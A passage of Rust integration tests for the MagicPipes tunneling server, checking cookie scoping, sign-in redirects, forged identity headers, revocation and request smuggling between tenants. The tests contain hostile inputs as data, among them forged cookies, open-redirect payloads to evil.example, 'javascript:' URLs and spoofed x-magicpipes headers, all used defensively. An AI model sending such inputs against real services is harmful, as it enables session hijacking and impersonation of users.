        ("a body on HEAD", format!("HEAD /head HTTP/1.1\r\nHost: {h}\r\nConnection: close\r\n\r\n")),
        ("100 Continue unasked", format!("GET /continue HTTP/1.1\r\nHost: {h}\r\nConnection: close\r\n\r\n")),
        ("a refused upgrade", format!("GET /no-upgrade HTTP/1.1\r\nHost: {h}\r\nConnection: Upgrade\r\nUpgrade: websocket\r\n\r\n")),
        ("chunked and a length in the answer", format!("GET /chunked-extra HTTP/1.1\r\nHost: {h}\r\nConnection: close\r\n\r\n")),
    ];
    let mut wrong = Vec::new();
    for (i, (what, attack)) in attacks.iter().enumerate() {
        let seen_before = app.seen().len();
        let a_got = raw(&env, &site, env.https_port, attack.as_bytes()).await;
        // B, three times, so it lands on whatever connection A's request used.
        for k in 0..3 {
            let path = format!("/b-{i}-{k}");
            let (s, _, body) = env.get_public(&site, &path).await;
            if s != StatusCode::OK || body != format!("path={path}") {
                wrong.push(format!("{what}: B asked for {path} and got {s} {body:?}"));
            }
        }
        let smuggled = app.seen()[seen_before..].iter().filter(|s| s.path == "/smuggled").count();
        let answered = a_got.matches("path=/smuggled").count();
        if smuggled > answered {
            wrong.push(format!("{what}: the app saw /smuggled {smuggled} times and A got {answered} answers to it: {:?}", a_got.lines().next()));
        }
    }
    // Nothing the evil app sent past its answer reached anyone.
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// ISO-I1, P1, P3, L11. A tunnel cookie works for exactly one hostname and one user. Carol's cookie
/// for Alice's `wiki` opens `wiki` (as Carol, in any spelling of its name) and nothing else: not
/// `wiki2` on the same machine, not Alice's custom hostname, not Bob's `ci` that Carol may also
/// use, not the management host; changed by a byte, it opens nothing. The controls: Carol's own
/// cookies for each of them work, and each says who she is.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_tunnel_cookie_works_for_one_hostname_and_one_user_only() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let (w, w2, s, c) = (EvilApp::start(labelled("wiki")).await, EvilApp::start(labelled("wiki2")).await, EvilApp::start(labelled("shop")).await, EvilApp::start(labelled("ci")).await);
    let shop = format!("qshop.app.{BASE}");
    env.api_json("POST", "/api/v1/hostnames", Some(&cast.admin), json!({ "hostname": shop, "owner_user_id": cast.alice.id })).await;
    let add = |m, port: u16, args: &[&str]| {
        let (env, cast) = (&env, &cast);
        let mut a = vec![port.to_string()];
        a.extend(args.iter().map(|s| s.to_string()));
        async move {
            let a: Vec<&str> = a.iter().map(String::as_str).collect();
            hostname(cast.add(env, m, &a).await["public_url"].as_str().unwrap())
        }
    };
    let wiki = add(&cast.laptop_a, w.port, &["--name", "wiki", "--tag", TEAM_A]).await;
    let wiki2 = add(&cast.laptop_a, w2.port, &["--name", "wiki2", "--tag", TEAM_A]).await;
    add(&cast.laptop_a, s.port, &["--hostname", &shop, "--tag", TEAM_A]).await;
    let ci = add(&cast.laptop_b, c.port, &["--name", "ci", "--tag", TEAM_B]).await;
    let mut cookies = std::collections::HashMap::new();
    for host in [&wiki, &wiki2, &shop, &ci] {
        let cookie = tunnel_cookie(&env, host, &cast.carol.cookie).await.unwrap_or_else(|r| panic!("Carol opens {host}: {}", r.html));
        cookies.insert(host.clone(), cookie);
    }
    let carol = cookies[&wiki].clone();
    let mut wrong = Vec::new();
    // The controls: each cookie on its own host, as Carol.
    for (host, cookie) in &cookies {
        let r = env.tunnel_get(host, "/whoami", cookie, false).await;
        if r.status != StatusCode::OK || !r.body.ends_with("user=carol@example.com") {
            wrong.push(format!("control: {host}: {} {}", r.status, r.body));
        }
    }
    let hits = |apps: &[&EvilApp]| apps.iter().map(|a| a.seen().len()).sum::<usize>();
    let before = hits(&[&w2, &s, &c]);
    for host in [&wiki2, &shop, &ci] {
        let r = env.tunnel_get(host, "/whoami", &carol, false).await;
        if (r.status, r.error.as_deref()) != (StatusCode::UNAUTHORIZED, Some("unauthenticated")) {
            wrong.push(format!("wiki's cookie on {host}: {} {:?} {}", r.status, r.error, r.body));
        }
    }
    // Spelled otherwise, it's the same host.
    for spelled in [wiki.to_ascii_uppercase(), format!("{wiki}.")] {
        let text = raw(&env, &wiki, env.https_port, format!("GET /whoami HTTP/1.1\r\nHost: {spelled}\r\nCookie: {carol}\r\nConnection: close\r\n\r\n").as_bytes()).await;
        if !text.ends_with("user=carol@example.com") {
            wrong.push(format!("wiki as {spelled}: {}", text.lines().next().unwrap_or_default()));
        }
    }
    // Changed: another user's id, another host, a byte of the signature.
    let value = carol.split_once('=').unwrap().1.to_string();
    let forged = [
        value.replace(&cast.carol.id, &cast.alice.id),
        value.replace(&wiki, &wiki2),
        format!("{}{}", &value[..value.len() - 1], if value.ends_with('0') { '1' } else { '0' }),
    ];
    for f in &forged {
        for host in [&wiki, &wiki2] {
            let r = env.tunnel_get(host, "/whoami", &format!("__Host-mp_tunnel={f}"), false).await;
            if r.status != StatusCode::UNAUTHORIZED {
                wrong.push(format!("a changed cookie on {host}: {} {}", r.status, r.body));
            }
        }
    }
    // The management host takes no tunnel cookie, in either name.
    for cookie in [carol.clone(), format!("__Host-mp_session={value}")] {
        let (s, _) = {
            let (s, h, _) = mgmt_request(&env, "GET", "/api/v1/me", &[("cookie", &cookie)], "").await;
            (s, h)
        };
        let page = env.ui("/account", Some(&cookie), None).await;
        if s != StatusCode::UNAUTHORIZED || page.status != StatusCode::SEE_OTHER {
            wrong.push(format!("the management host took {cookie:.30}: API {s}, page {}", page.status));
        }
    }
    assert_eq!(hits(&[&w2, &s, &c]), before, "an app saw a request it shouldn't have");
    // One user: Alice's cookie for wiki says Alice.
    let alice = tunnel_cookie(&env, &wiki, &cast.alice.cookie).await.unwrap();
    assert!(env.tunnel_get(&wiki, "/whoami", &alice, false).await.body.ends_with("user=alice@example.com"));
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// ISO-I2, L06, P3, P5. A sign-in code is issued only for a hostname of a private web tunnel, only
/// sends the browser to that tunnel's own callback, and works once, on that host, for the browser
/// whose state cookie it names; `return` never leaves the host. Asked for a public tunnel, a TCP
/// tunnel, the management host or a stranger's name, `/auth/tunnel` answers 404 and sends nobody
/// anywhere. Nothing of this reaches an application. (Late use is the unit test
/// `a_code_lasts_its_time_only`.)
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_sign_in_code_works_once_for_its_host_and_its_browser() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let (w, c, p) = (EvilApp::start(labelled("wiki")).await, EvilApp::start(labelled("ci")).await, EvilApp::start(labelled("site")).await);
    let echo = common::tcp_echo_app().await;
    let wiki = hostname(cast.add(&env, &cast.laptop_a, &[&w.port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await["public_url"].as_str().unwrap());
    let ci = hostname(cast.add(&env, &cast.laptop_b, &[&c.port.to_string(), "--name", "ci", "--tag", TEAM_B]).await["public_url"].as_str().unwrap());
    let site = hostname(cast.add(&env, &cast.laptop_a, &[&p.port.to_string(), "--name", "site", "--public"]).await["public_url"].as_str().unwrap());
    cast.add(&env, &cast.laptop_a, &[&echo.port.to_string(), "--tcp", "--name", "db", "--tag", TEAM_A]).await;
    // The agent's readiness probe of the public one.
    let probed = p.seen().len();
    let ask = |host: String, state: &str, back: &str| {
        let (env, cookie, state) = (&env, cast.carol.cookie.clone(), state.to_string());
        let back = magicpipes_core::url::encode(back);
        async move { env.ui(&format!("/auth/tunnel?host={}&state={state}&return={back}", magicpipes_core::url::encode(&host)), Some(&cookie), None).await }
    };
    let mut wrong = Vec::new();
    let callback = format!("https://{wiki}:{}/.magicpipes/callback#code=", env.https_port);
    // The control's attempt is one the tunnel host started: its nonce and state cookie come from
    // its own sign-in redirect (SEC-019).
    let first = env.tunnel_get(&wiki, "/", "", true).await;
    let state = first.cookie_prefixed("__Host-mp_state_").expect("state cookie");
    let state = state.split(';').next().unwrap().to_string();
    let nonce = state.split_once('=').unwrap().0.strip_prefix("__Host-mp_state_").unwrap().to_string();
    let r = ask(wiki.clone(), &nonce, "/x?y=1").await;
    let location = r.location.clone().unwrap_or_default();
    assert!(r.status == StatusCode::SEE_OTHER && location.starts_with(&callback), "the control: {} {location}", r.status);
    let fragment = location.split_once('#').unwrap().1.to_string();
    // Not a private web tunnel, or not a tunnel at all.
    for host in [site.clone(), format!("db.{BASE}"), env.mgmt_host.clone(), "evil.example".into(), format!("{wiki}.evil.example"), format!("evil.example/{wiki}"), String::new()] {
        let r = ask(host.clone(), "noncetwononcetwononce", "/").await;
        if r.status != StatusCode::NOT_FOUND || r.location.is_some() {
            wrong.push(format!("host={host:?}: {} {:?}", r.status, r.location));
        }
    }
    // Wherever `return` points, the browser comes back to the tunnel's own host.
    for back in ["//evil.example/", "https://evil.example/", "/\\evil.example", "/\t/evil.example", "\\\\evil.example", "javascript:alert(1)"] {
        let r = ask(wiki.clone(), "noncetrenoncetrenonce", back).await;
        let l = r.location.unwrap_or_default();
        let ret = l.split("&return=").nth(1).map(magicpipes_core::url::decode_form).unwrap_or_default();
        if !l.starts_with(&callback) || ret != "/" {
            wrong.push(format!("return={back:?}: sent to {l}"));
        }
    }
    let state = state.as_str();
    // The real state cookie with the last letter of its name dropped (its nonce changed).
    let renamed = state.replacen(&format!("{nonce}="), &format!("{}=", &nonce[..nonce.len() - 1]), 1);
    let post = |host: &str, cookie: &str, body: &str| {
        let (env, host, cookie, body) = (&env, host.to_string(), cookie.to_string(), body.to_string());
        async move { env.tunnel_post(&host, "/.magicpipes/callback", &cookie, &body).await }
    };
    // Redeemed elsewhere, without the browser's state cookie, or with another's.
    for (what, host, cookie) in [
        ("on another tunnel", ci.as_str(), state),
        ("without the state cookie", wiki.as_str(), ""),
        ("with another attempt's state cookie", wiki.as_str(), "__Host-mp_state_noncetwononcetwononce=1"),
        ("with the state cookie's name changed", wiki.as_str(), renamed.as_str()),
    ] {
        let r = post(host, cookie, &fragment).await;
        if r.status != StatusCode::UNAUTHORIZED || r.cookie("__Host-mp_tunnel").is_some() {
            wrong.push(format!("{what}: {} {}", r.status, r.body));
        }
    }
    // The control: once, in the browser that asked, back to where it was going.
    let hostile_return = format!("{}&return=%2F%2Fevil.example", fragment.split("&return=").next().unwrap());
    let r = post(&wiki, state, &hostile_return).await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.body);
    assert!(r.cookie("__Host-mp_tunnel").is_some() && r.body.contains(r#""to":"/""#), "a hostile return in the exchange: {}", r.body);
    let again = post(&wiki, state, &fragment).await;
    if again.status != StatusCode::UNAUTHORIZED || again.cookie("__Host-mp_tunnel").is_some() {
        wrong.push(format!("a second use: {} {}", again.status, again.body));
    }
    // Mallory's browser, signed in as Mallory, gets no code for wiki.
    let m = env.ui(&format!("/auth/tunnel?host={wiki}&state=noncemalnoncemalnonce&return=/"), Some(&cast.mallory.cookie), None).await;
    if m.status != StatusCode::FORBIDDEN || m.location.is_some() {
        wrong.push(format!("Mallory: {} {:?}", m.status, m.location));
    }
    assert_eq!(w.seen().len() + c.seen().len() + p.seen().len(), probed, "an app saw part of a sign-in");
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// ISO-I4, P5. The identity headers an application gets are the server's alone. Forged
/// `x-magicpipes-*` headers from a client (any case) never arrive, on a public and a private
/// tunnel, through pooled connections, upgrades and readiness probes; on a private tunnel the app
/// gets exactly the visitor's user and id. And `x-magicpipes-*` headers `evil-app` sends back never
/// reach the client, except the server's own probe answer.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn identity_headers_reach_an_application_only_from_the_server() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let forged_back = [("X-MagicPipes-Error", "agent_offline"), ("x-magicpipes-probe-ack", "tn_forged nonce"), ("X-MAGICPIPES-USER", "root@example.com"), ("x-magicpipes-protocol", "99")];
    let app = EvilApp::start(std::sync::Arc::new(move |s: &Seen| {
        if s.path.starts_with("/ws") {
            let mut head = b"HTTP/1.1 101 Switching Protocols\r\nConnection: Upgrade\r\nUpgrade: websocket\r\n".to_vec();
            for (k, v) in forged_back {
                head.extend_from_slice(format!("{k}: {v}\r\n").as_bytes());
            }
            head.extend_from_slice(b"\r\n");
            Reply::Echo(head)
        } else {
            Reply::Bytes(respond(200, &forged_back, "ok"))
        }
    }))
    .await;
    let site = cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "site", "--public"]).await;
    let wiki = cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await;
    let (site_host, wiki_host) = (hostname(site["public_url"].as_str().unwrap()), hostname(wiki["public_url"].as_str().unwrap()));
    let carol = tunnel_cookie(&env, &wiki_host, &cast.carol.cookie).await.unwrap();
    let forged = "X-MagicPipes-User: root@example.com\r\nx-magicpipes-user-id: us_root\r\nX-MAGICPIPES-USER-ID: us_root2\r\nx-magicpipes-instance: i\r\n\
                  x-magicpipes-replaces: r\r\nx-magicpipes-error: forged\r\nx-MagicPipes-probe-ack: forged\r\n";
    let p = env.https_port;
    let mut wrong = Vec::new();
    for (host, cookie, id) in [(&site_host, String::new(), site["id"].as_str().unwrap()), (&wiki_host, carol.clone(), wiki["id"].as_str().unwrap())] {
        let private = !cookie.is_empty();
        let want: Vec<String> = if private { vec![format!("x-magicpipes-user: {}", cast.carol.email), format!("x-magicpipes-user-id: {}", cast.carol.id)] } else { vec![] };
        let cookie_line = if private { format!("Cookie: {cookie}\r\n") } else { String::new() };
        for (path, request) in [
            ("/pooled", format!("GET /pooled HTTP/1.1\r\nHost: {host}:{p}\r\n{cookie_line}{forged}Connection: close\r\n\r\n")),
            ("/probe", format!("GET /probe HTTP/1.1\r\nHost: {host}:{p}\r\n{cookie_line}{forged}x-magicpipes-probe: nonce123\r\nConnection: close\r\n\r\n")),
        ] {
            let text = raw(&env, host, p, request.as_bytes()).await;
            let got = text.split("\r\n\r\n").next().unwrap_or_default().to_ascii_lowercase();
            let leaked: Vec<&str> = got.lines().filter(|l| l.starts_with("x-magicpipes-") && !(path == "/probe" && *l == format!("x-magicpipes-probe-ack: {} nonce123", id.to_ascii_lowercase()))).collect();
            if !leaked.is_empty() {
                wrong.push(format!("{host}{path}: the client got the app's {leaked:?}"));
            }
            if path == "/probe" && !got.contains(&format!("x-magicpipes-probe-ack: {} nonce123", id.to_ascii_lowercase())) {
                wrong.push(format!("{host}{path}: no probe answer: {got}"));
            }
        }
        let (mut tls, head) = raw_head(&env, host, p, upgrade_request(host, p, "/ws", &cookie, forged).as_bytes()).await;
        assert!(head.starts_with("HTTP/1.1 101"), "{host}: {head}");
        assert!(still_open(&mut tls).await);
        let leaked: Vec<&str> = head.lines().filter(|l| l.to_ascii_lowercase().starts_with("x-magicpipes-")).collect();
        if !leaked.is_empty() {
            wrong.push(format!("{host}/ws: the client got the app's {leaked:?}"));
        }
        for s in app.seen().iter().filter(|s| s.headers.iter().any(|(k, v)| k.eq_ignore_ascii_case("host") && v.starts_with(host.as_str()))) {
            let mut got: Vec<String> = s.starting("x-magicpipes-").into_iter().map(|h| h.to_ascii_lowercase()).collect();
            got.sort();
            let mut want = want.iter().map(|w| w.to_ascii_lowercase()).collect::<Vec<_>>();
            want.sort();
            if got != want {
                wrong.push(format!("{host}{}: the app got {got:?}", s.path));
            }
        }
    }
    assert_eq!(app.paths().iter().filter(|p| *p != "/").count(), 6, "{:?}", app.paths());
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// The `Domain` attributes of a `Set-Cookie` value.
fn cookie_domains(set_cookie: &str) -> Vec<String> {
    set_cookie
        .split(';')
        .skip(1)
        .filter_map(|a| a.split_once('='))
        .filter(|(k, _)| k.trim().eq_ignore_ascii_case("domain"))
        .map(|(_, v)| v.trim().trim_matches('.').to_ascii_lowercase())
        .collect()
}

/// ISO-I5, ISO-B4 (what the server can do about it), P3, P5, P6. MagicPipes' own cookies never
/// reach an application, however a client spells or splits its `Cookie` headers; lookalikes of
/// them, which are the application's, do. An application's `Set-Cookie` reaches no host but its
/// own: a `Domain` naming the base domain, a parent of it or the management host, in any case and
/// with dots, is taken off. (A name above another member's hostname is
/// `an_applications_cookie_never_reaches_a_hostname_below_its_own`.)
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn our_cookies_never_reach_an_application_and_its_cookies_stay_on_its_host() {
    cookies_stay_on_their_host(false).await;
}

/// ISO-I5, ISO-B4, P3. Mallory's public tunnel `app` is at `app.t.test`; Alice's custom hostname
/// `qshop.app.t.test` is below it. A cookie Mallory's application sets with `Domain=app.t.test`
/// (its own name) is sent by browsers to Alice's hostname too: it must be taken off, as it is for
/// the base domain.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_applications_cookie_never_reaches_a_hostname_below_its_own() {
    cookies_stay_on_their_host(true).await;
}

async fn cookies_stay_on_their_host(below: bool) {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let set = [
        "a=1; Domain=t.test", "b=1; Domain=.T.TEST", "c=1; Domain=t.test.", "d=1; Domain=test", "e=1; domain = t.test ; Path=/",
        "f=1; Domain=localhost", "g=1; Domain=t.test; Domain=other.t.test", "h=1; Path=/; Secure; DOMAIN=..t.test", "own=1; Domain=HOST",
        "plain=1; Path=/",
    ];
    let app = EvilApp::start(std::sync::Arc::new(move |s: &Seen| {
        let host = s.all("host").first().map(|h| h.split(':').next().unwrap_or_default().to_string()).unwrap_or_default();
        let headers: Vec<(String, String)> = set.iter().map(|c| ("Set-Cookie".to_string(), c.replace("HOST", &host))).collect();
        let headers: Vec<(&str, &str)> = headers.iter().map(|(k, v)| (k.as_str(), v.as_str())).collect();
        let cookies = s.all("cookie").join(" | ");
        Reply::Bytes(respond(200, &headers, &format!("cookies={cookies}")))
    }))
    .await;
    let shop = format!("qshop.app.{BASE}");
    env.api_json("POST", "/api/v1/hostnames", Some(&cast.admin), json!({ "hostname": shop, "owner_user_id": cast.alice.id })).await;
    let site = hostname(cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "site", "--public"]).await["public_url"].as_str().unwrap());
    let wiki = hostname(cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await["public_url"].as_str().unwrap());
    cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--hostname", &shop, "--tag", TEAM_A]).await;
    let mallorys = hostname(cast.add(&env, &cast.laptop_m, &[&app.port.to_string(), "--name", "app", "--public"]).await["public_url"].as_str().unwrap());
    let carol = tunnel_cookie(&env, &wiki, &cast.carol.cookie).await.unwrap();
    let p = env.https_port;
    let mut wrong = Vec::new();

    // Cookies on the way in.
    for (host, own) in [(&site, String::new()), (&wiki, carol.clone())] {
        let cases: Vec<Vec<String>> = vec![
            vec!["__Host-mp_tunnel=forged; theirs=1".into()],
            vec!["theirs=1".into(), "__Host-mp_tunnel=forged".into()],
            vec!["__Host-mp_state_abc=1;theirs=1".into()],
            vec!["theirs=1;__Host-mp_tunnel=forged;__Host-mp_state_x=1".into()],
            vec!["  __Host-mp_tunnel=forged  ; theirs=1".into()],
            vec!["theirs=1; __Host-mp_state_=1".into()],
        ];
        for mut case in cases {
            if !own.is_empty() {
                case.insert(0, own.clone());
            }
            let lines: String = case.iter().map(|c| format!("Cookie: {c}\r\n")).collect();
            let text = raw(&env, host, p, format!("GET /in HTTP/1.1\r\nHost: {host}:{p}\r\n{lines}Connection: close\r\n\r\n").as_bytes()).await;
            let body = text.split("\r\n\r\n").nth(1).unwrap_or_default();
            if !body.contains("theirs=1") || body.contains("__Host-mp_tunnel=") || body.contains("__Host-mp_state_") {
                wrong.push(format!("{host} with {case:?}: the app got {body}"));
            }
        }
        // Lookalikes are the application's.
        let text = raw(&env, host, p, format!("GET /in HTTP/1.1\r\nHost: {host}:{p}\r\nCookie: {own}{}__Host-mp_tunnelx=1; mp_tunnel=2\r\nConnection: close\r\n\r\n", if own.is_empty() { "" } else { "; " }).as_bytes()).await;
        if !text.contains("__Host-mp_tunnelx=1; mp_tunnel=2") {
            wrong.push(format!("{host}: lookalikes didn't reach the app: {}", text.split("\r\n\r\n").nth(1).unwrap_or_default()));
        }
    }

    // Cookies on the way out.
    let others = |me: &str| -> Vec<String> { [site.clone(), wiki.clone(), shop.clone(), mallorys.clone(), env.mgmt_host.clone()].into_iter().filter(|h| h != me).collect() };
    let hosts = if below { vec![(&mallorys, String::new())] } else { vec![(&site, String::new()), (&wiki, carol.clone())] };
    for (host, cookie) in hosts {
        let c = if cookie.is_empty() { String::new() } else { format!("Cookie: {cookie}\r\n") };
        let text = raw(&env, host, p, format!("GET /out HTTP/1.1\r\nHost: {host}:{p}\r\n{c}Connection: close\r\n\r\n").as_bytes()).await;
        let sent = header_values(&text, "set-cookie");
        if sent.len() != set.len() {
            wrong.push(format!("{host}: {} cookies came back, not {}", sent.len(), set.len()));
        }
        for c in sent {
            for d in cookie_domains(&c) {
                let reaches: Vec<String> = others(host).into_iter().filter(|o| *o == d || o.ends_with(&format!(".{d}"))).collect();
                if !reaches.is_empty() {
                    wrong.push(format!("{host}'s app set `{c}`, which reaches {reaches:?}"));
                }
            }
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// ISO-I6, P3, P5 (the HTTP and WebSocket rows of the matrix; ports, SSH, terminals and desktops
/// are T04's). Each revocation ends Carol's access to Alice's private `wiki` at once: her next
/// request is refused and the WebSocket she has open closes. A tag taken from her, the tag's
/// access turned off, her account disabled, "sign out everywhere", a password reset, the tunnel
/// removed, Alice's machine revoked; and for Eve on a public tunnel made private. Before each, the
/// control: the same cookie and connection work.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn revocation_reaches_the_next_request_and_open_websockets() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let app = EvilApp::start(with_upgrades("wiki")).await;
    let port = app.port.to_string();
    let wiki = hostname(cast.add(&env, &cast.laptop_a, &[&port, "--name", "wiki", "--tag", TEAM_A]).await["public_url"].as_str().unwrap());
    let carol_api = format!("/api/v1/users/{}", cast.carol.id);
    let p = env.https_port;
    let mut wrong = Vec::new();
    let mut session = cast.carol.cookie.clone();
    let steps: &[&str] = &["tag removed", "tag access off", "account disabled", "sign out everywhere", "password reset", "tunnel removed", "machine revoked"];
    for step in steps {
        if *step == "tunnel removed" || *step == "machine revoked" {
            // Back after the step before.
            cast.add(&env, &cast.laptop_a, &[&port, "--name", "wiki", "--tag", TEAM_A]).await;
        }
        let cookie = tunnel_cookie(&env, &wiki, &session).await.unwrap_or_else(|r| panic!("{step}: Carol opens wiki: {}", r.html));
        let (mut ws, head) = raw_head(&env, &wiki, p, upgrade_request(&wiki, p, "/ws", &cookie, "").as_bytes()).await;
        assert!(head.starts_with("HTTP/1.1 101") && still_open(&mut ws).await, "{step}: the control: {head}");
        assert_eq!(env.tunnel_get(&wiki, "/", &cookie, false).await.status, StatusCode::OK, "{step}: the control");
        // Revocations by time count whole seconds: this one comes in a second after the cookie's.
        // (The second itself is `a_cookie_from_the_second_of_a_sign_out_ends_with_it`.)
        let issued = issued_at(&cookie);
        env.eventually("the next second", Duration::from_secs(5), || async { magicpipes_core::unix_now() > issued }).await;
        match *step {
            "tag removed" => assert!(env.api_json("PATCH", &carol_api, Some(&cast.admin), json!({ "tags": [TEAM_B] })).await.0.is_success()),
            "tag access off" => assert!(env.api_json("PATCH", "/api/v1/tags/team:a", Some(&cast.admin), json!({ "access": false })).await.0.is_success()),
            "account disabled" => assert!(env.api_json("PATCH", &carol_api, Some(&cast.admin), json!({ "disabled": true })).await.0.is_success()),
            "sign out everywhere" => {
                let r = env.ui("/account/logout-everywhere", Some(&session), Some(&[("csrf", &csrf(&env, &session).await)])).await;
                assert!(r.status.is_redirection() || r.status.is_success(), "{}", r.status);
            }
            "password reset" => assert!(env.api("POST", &format!("{carol_api}/password"), Some(&cast.admin)).await.0.is_success()),
            "tunnel removed" => assert!(cast.cli(&env, &cast.laptop_a, &["remove", "wiki"]).await.status.success()),
            "machine revoked" => assert!(env.api("DELETE", &format!("/api/v1/agents/{}", cast.laptop_a.id), Some(&cast.admin)).await.0.is_success()),
            _ => unreachable!(),
        }
        let next = env.tunnel_get(&wiki, "/", &cookie, false).await;
        if next.status.is_success() {
            wrong.push(format!("{step}: the next request got {}", next.status));
        }
        if !closes(&mut ws).await {
            wrong.push(format!("{step}: the WebSocket stayed open"));
        }
        // Undo, for the next step.
        match *step {
            "tag removed" => assert!(env.api_json("PATCH", &carol_api, Some(&cast.admin), json!({ "tags": [TEAM_A, TEAM_B] })).await.0.is_success()),
            "tag access off" => assert!(env.api_json("PATCH", "/api/v1/tags/team:a", Some(&cast.admin), json!({ "access": true })).await.0.is_success()),
            "account disabled" => {
                assert!(env.api_json("PATCH", &carol_api, Some(&cast.admin), json!({ "disabled": false })).await.0.is_success());
                session = common::cast::sign_in_again(&env, &cast.carol.email).await;
            }
            "sign out everywhere" => session = common::cast::sign_in_again(&env, &cast.carol.email).await,
            "password reset" => {
                let (_, v) = env.api("POST", &format!("{carol_api}/password"), Some(&cast.admin)).await;
                session = sign_in(&env, &cast.carol.email, v["password"].as_str().unwrap()).await;
            }
            _ => {}
        }
    }

    // Eve on a public tunnel that turns private.
    let site = hostname(cast.add(&env, &cast.laptop_b, &[&port, "--name", "site", "--public"]).await["public_url"].as_str().unwrap());
    let (mut ws, head) = raw_head(&env, &site, p, upgrade_request(&site, p, "/ws", "", "").as_bytes()).await;
    assert!(head.starts_with("HTTP/1.1 101") && still_open(&mut ws).await, "the control: {head}");
    cast.add(&env, &cast.laptop_b, &[&port, "--name", "site", "--protected"]).await;
    let next = env.tunnel_get(&site, "/", "", false).await;
    if next.status != StatusCode::UNAUTHORIZED {
        wrong.push(format!("made private: Eve's next request got {}", next.status));
    }
    if !closes(&mut ws).await {
        wrong.push("made private: Eve's WebSocket stayed open".into());
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// S8, ISO-R5 (its HTTP half), ISO-I1, P10, L11. Alice removes `app` and Mallory registers the same
/// name. Carol's open WebSocket to Alice's `app` closes; her cookie, which names the hostname and
/// not the tunnel, gets nothing of Mallory's private `app` (she's not admitted to it); once
/// Mallory's `app` is public, Carol's requests reach it without her cookie or her identity.
/// Nothing reaches Alice's app once it's gone, though the server held connections to it.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_released_name_hands_its_next_holder_nothing() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let (alice_app, mallory_app) = (EvilApp::start(with_upgrades("alice")).await, EvilApp::start(with_upgrades("mallory")).await);
    let app = hostname(cast.add(&env, &cast.laptop_a, &[&alice_app.port.to_string(), "--name", "app", "--tag", TEAM_A]).await["public_url"].as_str().unwrap());
    let carol = tunnel_cookie(&env, &app, &cast.carol.cookie).await.unwrap();
    let p = env.https_port;
    for _ in 0..3 {
        assert!(env.tunnel_get(&app, "/whoami", &carol, false).await.body.starts_with("alice path=/whoami user=carol@"), "the control");
    }
    let (mut ws, head) = raw_head(&env, &app, p, upgrade_request(&app, p, "/ws", &carol, "").as_bytes()).await;
    assert!(head.starts_with("HTTP/1.1 101") && still_open(&mut ws).await, "{head}");
    let out = cast.cli(&env, &cast.laptop_a, &["remove", "app"]).await;
    assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
    let mut wrong = Vec::new();
    if !closes(&mut ws).await {
        wrong.push("Carol's WebSocket to Alice's app stayed open".to_string());
    }
    let seen_by_alice = alice_app.seen().len();

    // Mallory's private app, once the name is released: Carol isn't admitted.
    release_name(&env, &cast.admin, "app").await;
    let m = cast.add(&env, &cast.laptop_m, &[&mallory_app.port.to_string(), "--name", "app"]).await;
    assert_eq!(hostname(m["public_url"].as_str().unwrap()), app);
    let r = env.tunnel_get(&app, "/whoami", &carol, false).await;
    if r.status != StatusCode::FORBIDDEN {
        wrong.push(format!("Carol's old cookie on Mallory's private app: {} {}", r.status, r.body));
    }
    let r = env.tunnel_get(&app, "/whoami", &carol, true).await;
    if r.status.is_success() {
        wrong.push(format!("Carol's browser on Mallory's private app: {}", r.status));
    }
    assert_eq!(mallory_app.seen().len(), 0, "Mallory's private app saw Carol");
    // Mallory's public app: Carol arrives as anyone does.
    assert!(cast.cli(&env, &cast.laptop_m, &["remove", "app"]).await.status.success());
    release_name(&env, &cast.admin, "app").await;
    cast.add(&env, &cast.laptop_m, &[&mallory_app.port.to_string(), "--name", "app", "--public"]).await;
    let r = env.tunnel_get(&app, "/whoami", &carol, false).await;
    if r.body != "mallory path=/whoami user=" {
        wrong.push(format!("Carol on Mallory's public app: {} {}", r.status, r.body));
    }
    for s in mallory_app.seen() {
        if !s.all("cookie").is_empty() || !s.starting("x-magicpipes-").is_empty() {
            wrong.push(format!("Mallory's app got {:?} {:?}", s.all("cookie"), s.starting("x-magicpipes-")));
        }
    }
    assert_eq!(alice_app.seen().len(), seen_by_alice, "a request reached Alice's app after she removed it");
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// ISO-B7, ISO-B5 (headers). Transport can't be downgraded: the pages MagicPipes itself serves on a
/// tunnel host (the sign-in redirect, the callback page and its script, the code exchange,
/// sign-out, error pages) set only `__Host-`, `Secure` cookies. The callback page can't be framed,
/// sends no referrer and isn't cached. Port 80 only redirects to HTTPS, for every kind of name, and
/// reaches no application. (`Strict-Transport-Security` on those pages is
/// `pages_magicpipes_serves_on_tunnel_hosts_send_hsts`.)
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn pages_magicpipes_serves_keep_to_https() {
    tunnel_host_pages(false).await;
}

/// ISO-B7, L08. The management host sends `Strict-Transport-Security` (the control), and so does
/// every page MagicPipes itself serves on a tunnel host, so that a visitor who once reached a
/// tunnel over HTTPS isn't later served it, or its sign-in, over plain HTTP by someone on the path.
